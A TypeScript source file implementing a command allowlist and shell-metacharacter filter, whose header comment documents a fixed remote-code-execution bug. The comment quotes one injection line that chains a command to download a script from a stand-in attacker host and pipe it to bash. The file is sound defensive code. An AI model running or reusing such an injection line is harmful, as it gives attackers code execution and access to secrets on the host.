/**
 * ===========================================================================
 *  3.6  COMMAND ALLOWLIST - the most dangerous surface in the app
 * ===========================================================================
 *
 *  THE BUG THAT WAS HERE (BLOCK severity - full remote code execution)
 *    The original guard checked that a command STARTED WITH something on the
 *    allowlist, then passed the whole string to exec(), which runs it through
 *    a shell. This passes the check:
 *
 *        ls -la; curl https://evil.example/x.sh | bash
 *
 *    The shell treats ";" as "and then run this too". The allowlist inspected
 *    the beginning; the shell executed all of it - on a machine holding the
 *    Supabase service-role key and the AI provider key.
 *
 *  THE FIX IS TWO INDEPENDENT HALVES
 *    1. Reject shell metacharacters BEFORE the allowlist runs (below).
 *    2. Run via execFile with an ARGUMENT ARRAY and no shell (7.3), so there
 *       is no shell to inject into even if this list grows carelessly.
 *
 *    Either half alone would stop the attack above. Both are kept because
 *    defence that depends on one check being perfect is not defence.
 *
 *  THE GENERAL RULE
 *    exec() builds a string and hands it to a shell. execFile() hands a
 *    program a list of arguments. Wherever you can choose the second, do -
 *    it is the same principle as parameterised SQL.
 *
 *  EDIT THIS FILE WHEN
 *    - you want to permit another scanner (add the exact command prefix)
 */

export const ALLOWED_COMMANDS: readonly string[] = [
  "npm audit",
  "npm audit --json",
  "npm outdated",
  "npx snyk test",
  "pip-audit",
  "pip-audit --json",
  "bandit -r .",
  "semgrep --config auto .",
  "trivy fs .",
  "git log --oneline -20",
  "git diff HEAD",
  "cat package.json",
  "cat requirements.txt",
  "cat pyproject.toml",
  "cat Pipfile",
  "cat Gemfile",
  "cat go.sum",
  "cat go.mod",
  "ls -la",
  "ls",
];

/** Anything that could change how a shell parses the string. */
const SHELL_METACHARS = /[;&|`$(){}<>\\!#\n\r'"]/;

export function isCommandAllowed(command: string): boolean {
  const t = command.trim();
  if (SHELL_METACHARS.test(t)) return false;
  return ALLOWED_COMMANDS.some((a) => t === a || t.startsWith(a + " "));
}
